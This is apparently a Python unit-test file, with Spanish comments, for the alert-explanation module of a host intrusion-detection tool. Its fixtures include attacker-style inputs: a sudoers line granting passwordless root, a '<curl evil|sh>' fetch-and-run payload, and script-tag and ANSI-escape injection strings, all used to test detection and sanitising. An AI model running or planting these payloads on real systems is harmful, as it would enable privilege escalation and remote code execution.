"""Pista Q · M1 — alertas que se explican solas + `arx explain`. Pruebas (TDD: yo implemento `explain.py`).

Spec: DevelopDocs/pistas/s/m1-explain-spec.md. El grueso vive en `arx.modules.explain` (módulo nuevo, para no
tocar lo que comparte I). `response.handle` solo añade campos opcionales; `cli` solo añade el subcomando.
"""
import os
import shutil

os.environ["ARX_LANG"] = "es"

import json
import sys
import unittest

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "src"))

from arx.modules import explain  # noqa: E402
from unittest import mock  # noqa: E402


def _integrity_incident(**kw):
    base = {"kind": "incident", "at": "2026-11-15T10:00:00+00:00", "fp": "a1b2c3d4e5", "sev": "crit",
            "detail": "/etc/sudoers.d/x: sudoers_d grants something new — by /usr/bin/sed (pid 10, uid 0)",
            "tier": 2, "finding_kind": "integrity", "reversible": True,
            "target": {"file": "sudoers_d", "path": "/etc/sudoers.d/x"}, "set": "integrity", "item": "sudoers_d",
            "why": "critical file altered", "pending_id": "a1b2c3",
            "evidence": {"path": "/etc/sudoers.d/x", "diff": "+nobody ALL=(ALL) NOPASSWD: ALL",
                         "by": [{"exe": "/usr/bin/sed", "pid": 10, "uid": 0}]},
            "actions": ["arx authorize a1b2c3", "arx accept a1b2c3d4e5", "arx restore a1b2c3d4e5"]}
    base.update(kw)
    return base


class EvidenceByType(unittest.TestCase):

    def test_integrity_evidence_has_path_diff_and_author(self):
        f = {"kind": "integrity", "target": {"file": "sudoers_d", "path": "/etc/sudoers.d/x"},
             "diff": "+nobody ALL=(ALL) NOPASSWD: ALL",
             "by": [{"exe": "/usr/bin/sed", "pid": 10, "uid": 0, "at": 1.0}]}
        ev = explain.evidence_of(f)
        self.assertEqual(ev["path"], "/etc/sudoers.d/x")
        self.assertIn("NOPASSWD", ev["diff"])
        self.assertEqual(ev["by"][0]["exe"], "/usr/bin/sed")

    def test_author_is_capped_at_three(self):
        f = {"kind": "integrity", "target": {"path": "/x"},
             "by": [{"exe": f"/b{i}", "pid": i} for i in range(6)]}
        self.assertLessEqual(len(explain.evidence_of(f)["by"]), 3)

    def test_login_evidence(self):
        f = {"kind": "login_users", "target": {"user": "root@203.0.113.9"},
             "method": "publickey", "fingerprint": "SHA256:abc"}
        ev = explain.evidence_of(f)
        self.assertEqual(ev["origin"], "203.0.113.9")
        self.assertEqual(ev["method"], "publickey")
        self.assertEqual(ev["fingerprint"], "SHA256:abc")

    def test_process_and_network_evidence(self):
        p = explain.evidence_of({"kind": "executables", "target": {"exe": "/tmp/x", "pid": 7, "unit": "web.service"}})
        self.assertEqual(p["exe"], "/tmp/x")
        n = explain.evidence_of({"kind": "listen_ports", "target": {"port": 4444, "proto": "tcp", "exposed": "all"}})
        self.assertEqual(n["port"], 4444)

    def test_empty_fields_are_dropped(self):
        ev = explain.evidence_of({"kind": "integrity", "target": {"path": "/x"}})  # sin diff ni by
        self.assertEqual(ev, {"path": "/x"})

    def test_secrets_in_the_diff_are_redacted(self):
        f = {"kind": "integrity", "target": {"path": "/x"},
             "diff": "+ARX_OPENAI_API_KEY=sk-secret-value-123456789"}
        self.assertNotIn("sk-secret-value-123456789", explain.evidence_of(f)["diff"])


class Actions(unittest.TestCase):

    def test_tier2_pending_offers_authorize_and_accept(self):
        acts = explain.actions_for(_integrity_incident())
        self.assertTrue(any(a.startswith("arx authorize a1b2c3") for a in acts))
        self.assertTrue(any(a.startswith("arx accept a1b2c3d4e5") for a in acts))

    def test_integrity_does_not_offer_restore_but_authorize(self):
        # HZ#M1-2: restore recibe un qid de cuarentena; la restauración de integridad va por authorize
        acts = explain.actions_for(_integrity_incident())
        self.assertFalse(any(a.startswith("arx restore") for a in acts))
        self.assertTrue(any(a.startswith("arx authorize") for a in acts))

    def test_restore_only_with_a_real_quarantine_id(self):
        inc = {"finding_kind": "executables", "fp": "abc1234567", "qid": "q-20261115-ab-deadbeef",
               "target": {"exe": "/tmp/x"}}
        self.assertIn("arx restore q-20261115-ab-deadbeef", explain.actions_for(inc))

    def test_a_blocked_ip_offers_unblock_by_ip(self):
        inc = {"finding_kind": "auth_bruteforce", "fp": "deadbeef12", "sev": "high",
               "target": {"ip": "203.0.113.9"}, "status": "blocked"}
        self.assertTrue(any("unblock 203.0.113.9" in a for a in explain.actions_for(inc)))

    def test_a_port_block_is_lifted_by_fingerprint_not_proto_port(self):
        # HZ#M1-2: unblock resuelve por IP o por fp, nunca por «tcp:4444»
        inc = {"finding_kind": "listen_ports", "fp": "deadbeef12",
               "target": {"port": 4444, "proto": "tcp", "exposed": "all"}}
        acts = explain.actions_for(inc)
        self.assertIn("arx unblock deadbeef12", acts)
        self.assertFalse(any("tcp:4444" in a for a in acts))

    def test_a_locked_account_offers_unlock(self):
        inc = {"finding_kind": "login_users", "fp": "f00d", "target": {"user": "ana@1.2.3.4"},
               "status": "locked by model verdict"}
        self.assertTrue(any("unlock ana" in a for a in explain.actions_for(inc)))


class ActionsResolveToRealTargets(unittest.TestCase):
    """HZ#M1-2: cada acción sugerida, contra estado simulado, encuentra su objetivo (no basta argparse)."""

    def setUp(self):
        _arx_env = mock.patch.dict(os.environ)  # lo que esta prueba cambie del entorno se devuelve al acabar
        _arx_env.start()
        self.addCleanup(_arx_env.stop)
        import tempfile
        d = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, d, True)
        os.environ["ARX_STATE_DIR"] = os.path.join(d, "state")
        os.environ["ARX_CONFIG_DIR"] = os.path.join(d, "cfg")
        os.makedirs(os.environ["ARX_STATE_DIR"], exist_ok=True)
        os.makedirs(os.environ["ARX_CONFIG_DIR"], exist_ok=True)
        import importlib
        from arx import config
        importlib.reload(config)
        from arx.modules import response
        importlib.reload(response)
        self.r = response
        response._save_pending([{"id": "a1b2c3", "detail": "x", "remediation": "y", "sev": "crit"}])
        # en producción handle() crea el finding del fp antes de registrar; aquí se siembra igual
        response._save_findings({"a1b2c3d4e5": {"set": "integrity", "item": "sudoers_d", "detail": "x"},
                                 "portfp1234": {"set": "listen_ports", "item": "tcp 4444 all", "detail": "p"},
                                 "acctfp0000": {"set": "login_users", "item": "ana@203.0.113.9", "detail": "l"},
                                 "exe0000000": {"set": "executables", "item": "/tmp/evil", "detail": "e"}})
        response._save_blocks([
            {"fp": "portfp1234", "detail": "port", "revert": {"tool": "nft", "set_name": "block"}, "applied_at": "t"},
            {"fp": "ipfp000000", "detail": "ip", "revert": {"ip": "203.0.113.9"}, "applied_at": "t"},
            {"fp": "acctfp0000", "detail": "acct", "revert": {"tool": "usermod", "user": "ana"}, "applied_at": "t"},
        ])
        import json
        vault = config.state_dir() / "vault"
        vault.mkdir(exist_ok=True)
        (vault / "manifest.json").write_text(json.dumps(
            {str(vault / "q-x.bak"): {"quarantined_from": "/tmp/evil", "sha256": "ab", "at": "t"}}))

    def _resolves(self, action: str) -> bool:
        parts = action.split()
        verb, arg = parts[1], (parts[2] if len(parts) > 2 else "")
        if verb == "authorize":
            return arg in {p["id"] for p in self.r.list_pending()}
        if verb == "accept":
            e = self.r.load_findings().get(arg)
            return bool(e and e.get("set"))
        if verb == "unblock":
            blocks = self.r._load_blocks()
            return any(str((b.get("revert") or {}).get("ip") or "") == arg or str(b.get("fp") or "").startswith(arg)
                       for b in blocks)
        if verb == "unlock":
            return arg in {a["user"] for a in self.r.locked_accounts()}
        if verb == "restore":
            return arg in {q["id"] for q in self.r.list_quarantine()}
        return False

    def _check(self, incident):
        acts = explain.actions_for(incident)
        self.assertTrue(acts, f"sin acciones para {incident.get('finding_kind')}")
        for a in acts:
            self.assertTrue(self._resolves(a), f"la acción no encuentra su objetivo: {a!r}")

    def test_integrity_actions_resolve(self):
        self._check({"finding_kind": "integrity", "fp": "a1b2c3d4e5", "pending_id": "a1b2c3",
                     "reversible": True, "target": {"path": "/etc/sudoers.d/x"}})

    def test_port_block_action_resolves(self):
        self._check({"finding_kind": "listen_ports", "fp": "portfp1234",
                     "target": {"port": 4444, "proto": "tcp", "exposed": "all"}})

    def test_ip_block_action_resolves(self):
        self._check({"finding_kind": "auth_bruteforce", "fp": "ipfp000000", "target": {"ip": "203.0.113.9"}})

    def test_locked_account_action_resolves(self):
        self._check({"finding_kind": "login_users", "fp": "acctfp0000", "status": "locked by model verdict",
                     "target": {"user": "ana@203.0.113.9"}})

    def test_quarantine_restore_action_resolves(self):
        self._check({"finding_kind": "executables", "fp": "exe0000000", "qid": "q-x.bak",
                     "target": {"exe": "/tmp/evil"}})


class FindAndRelated(unittest.TestCase):

    def setUp(self):
        self.incs = [
            _integrity_incident(fp="a1b2c3d4e5", pending_id="a1b2c3", at="2026-11-15T10:00:00+00:00"),
            {"kind": "incident", "fp": "99887766aa", "at": "2026-11-15T10:02:00+00:00",
             "finding_kind": "integrity", "target": {"path": "/etc/sudoers.d/x"}, "detail": "otra cosa"},
            {"kind": "accepted", "at": "2026-11-15T10:05:00+00:00", "detail": "sudoers_d"},
            {"kind": "incident", "fp": "0000000000", "at": "2026-11-15T12:00:00+00:00",
             "finding_kind": "integrity", "target": {"path": "/other"}, "detail": "lejana"},
        ]

    def test_find_by_full_fp(self):
        inc, err = explain.find(self.incs, "a1b2c3d4e5")
        self.assertIsNone(err); self.assertEqual(inc["fp"], "a1b2c3d4e5")

    def test_find_by_pending_id(self):
        inc, err = explain.find(self.incs, "a1b2c3")
        self.assertIsNone(err); self.assertEqual(inc["fp"], "a1b2c3d4e5")

    def test_find_by_unique_prefix(self):
        inc, err = explain.find(self.incs, "a1b2c3d4")
        self.assertIsNone(err); self.assertEqual(inc["fp"], "a1b2c3d4e5")

    def test_ambiguous_or_missing_prefix_errors(self):
        self.assertIsNotNone(explain.find(self.incs, "zzzz")[1])  # no existe
        incs = self.incs + [_integrity_incident(fp="a1b2c3d4ff", pending_id="a1b2c9")]
        self.assertIsNotNone(explain.find(incs, "a1b2c3d4")[1])  # ambiguo

    def test_related_by_path_and_window(self):
        inc, _ = explain.find(self.incs, "a1b2c3d4e5")
        rel = explain.related(self.incs, inc)
        fps = {r.get("fp") for r in rel}
        self.assertIn("99887766aa", fps)         # misma ruta y dentro de ±5 min
        self.assertNotIn("0000000000", fps)      # otra ruta y fuera de ventana

    def test_history_lists_the_accept(self):
        inc, _ = explain.find(self.incs, "a1b2c3d4e5")
        hist = explain.history(self.incs, inc)
        self.assertTrue(any(h.get("kind") == "accepted" for h in hist))


class Rendering(unittest.TestCase):

    def test_render_mentions_what_changed_who_why_and_actions(self):
        out = explain.render(_integrity_incident(), [])
        for piece in ("NOPASSWD", "/usr/bin/sed", "critical file altered", "arx authorize a1b2c3"):
            self.assertIn(piece, out)

    def test_json_mode_is_machine_readable(self):
        data = explain.render_json(_integrity_incident(), [])
        self.assertEqual(data["fp"], "a1b2c3d4e5")
        self.assertIn("evidence", data)
        json.dumps(data)  # serializable

    def test_missing_optional_fields_do_not_crash(self):
        old = {"kind": "incident", "at": "2026-01-01T00:00:00+00:00", "fp": "old0000000",
               "detail": "algo viejo sin campos nuevos", "sev": "high"}
        self.assertIn("algo viejo", explain.render(old, []))
        explain.render_json(old, [])


class InjectionDefense(unittest.TestCase):

    EVIL_DIFF = ("+*bold* `code` [x](http://evil) <b>html</b> \x1b[31mred\x1b[0m\n"
                 "+<script>alert(1)</script>\x07\x00")

    def test_terminal_output_has_no_control_sequences(self):
        inc = _integrity_incident()
        inc["evidence"]["diff"] = self.EVIL_DIFF
        out = explain.render(inc, [], color=True)
        self.assertNotIn("\x1b[31m", out)  # ANSI inyectado por el atacante, fuera
        self.assertNotIn("\x00", out)
        self.assertNotIn("\x07", out)

    def test_telegram_alert_shows_payload_but_no_control(self):
        # HZ#M1-1: Telegram va en texto PLANO. Borrar «<…>» escondería la carga al humano, así que el payload
        # debe SOBREVIVIR literal; solo se quitan los controles (ANSI, NUL, BEL).
        inc = _integrity_incident()
        inc["evidence"]["diff"] = "+ExecStart=/usr/bin/ok <curl evil|sh>"
        msg = explain.alert_text(inc, channel="telegram")
        self.assertIn("<curl evil|sh>", msg)   # el humano VE la carga escondida entre «<…>»
        inc["evidence"]["diff"] = self.EVIL_DIFF
        msg = explain.alert_text(inc, channel="telegram")
        self.assertIn("<script>", msg)          # literal, no se interpreta (texto plano)
        self.assertFalse(any(seq in msg for seq in ("\x1b", "\x00", "\x07")))

    def test_alert_fits_in_4096_chars_even_with_a_huge_diff(self):
        inc = _integrity_incident()
        inc["evidence"]["diff"] = "\n".join(f"+linea maliciosa muy larga numero {i} " * 5 for i in range(5000))
        msg = explain.alert_text(inc, channel="telegram")
        self.assertLessEqual(len(msg), 4096)
        self.assertIn("arx explain", msg)  # remite al detalle completo


class AlertForSweep(unittest.TestCase):
    """alert_for arma la alerta del barrido desde pares (hallazgo, desenlace) y respeta 4096."""

    def _pair(self, diff="+nobody ALL=(ALL) NOPASSWD: ALL"):
        f = {"kind": "integrity", "sev": "crit", "detail": "/etc/sudoers.d/x changed",
             "why": "posible persistencia", "target": {"path": "/etc/sudoers.d/x"}, "diff": diff,
             "by": [{"exe": "/usr/bin/sed", "pid": 10, "uid": 0}], "set": "integrity", "item": "sudoers_d"}
        o = {"fp": "a1b2c3d4e5", "pending_id": "a1b2c3", "tier": 2, "reversible": True, "status": "PENDING"}
        return (f, o)

    def test_builds_structured_alert_with_actions(self):
        msg = explain.alert_for([self._pair()], assessment="el modelo dice que es sospechoso")
        self.assertIn("NOPASSWD", msg)
        self.assertIn("arx authorize a1b2c3", msg)
        self.assertIn("el modelo dice que es sospechoso", msg)  # el análisis va en la alerta

    def test_many_findings_fall_back_to_one_line_each_under_4096(self):
        pairs = [self._pair(diff="+linea maliciosa larga " * 200) for _ in range(50)]
        msg = explain.alert_for(pairs)
        self.assertLessEqual(len(msg), 4096)
        self.assertIn("arx explain", msg)


class IncidentSizeCap(unittest.TestCase):

    def test_an_incident_is_capped_at_16kb(self):
        inc = _integrity_incident()
        inc["evidence"]["diff"] = "x" * (40 * 1024)
        capped = explain.cap_incident(inc)
        self.assertLessEqual(len(json.dumps(capped).encode("utf-8")), explain.MAX_INCIDENT_BYTES)
        self.assertEqual(capped["fp"], inc["fp"])  # no se pierde lo esencial

    def test_minimal_capped_incident_still_finds_its_action_targets(self):
        # el último recurso conserva lo que accept/authorize necesitan para localizar el incidente
        inc = _integrity_incident()
        inc["status"] = "PENDING (id a1b2c3)"
        inc["remediation"] = "revert to a known good copy"
        inc["by"] = [{"exe": f"/b{i}", "pid": i, "uid": 0} for i in range(5000)]  # fuerza el mínimo
        inc["evidence"]["by"] = inc["by"]
        capped = explain.cap_incident(inc)
        self.assertLessEqual(len(json.dumps(capped, ensure_ascii=False).encode("utf-8", "surrogatepass")),
                             explain.MAX_INCIDENT_BYTES)
        for k in ("fp", "set", "item", "finding_kind", "reversible"):
            self.assertEqual(capped.get(k), inc.get(k), k)
        acts = explain.actions_for(capped)
        self.assertIn("arx accept a1b2c3d4e5", acts)
        self.assertIn("arx authorize a1b2c3", acts)

    def test_cap_when_the_big_field_is_a_path_not_the_diff(self):
        # HZ#M1-3: lo grande puede ser detail/why/target (una ruta que elige el atacante)
        inc = _integrity_incident()
        inc["evidence"] = {"path": "/x" + "A" * (40 * 1024)}  # ruta enorme, sin diff
        inc["detail"] = "D" * (20 * 1024)
        capped = explain.cap_incident(inc)
        self.assertLessEqual(len(json.dumps(capped, ensure_ascii=False).encode("utf-8", "surrogatepass")),
                             explain.MAX_INCIDENT_BYTES)
        self.assertEqual(capped.get("fp"), inc["fp"])


if __name__ == "__main__":
    unittest.main()
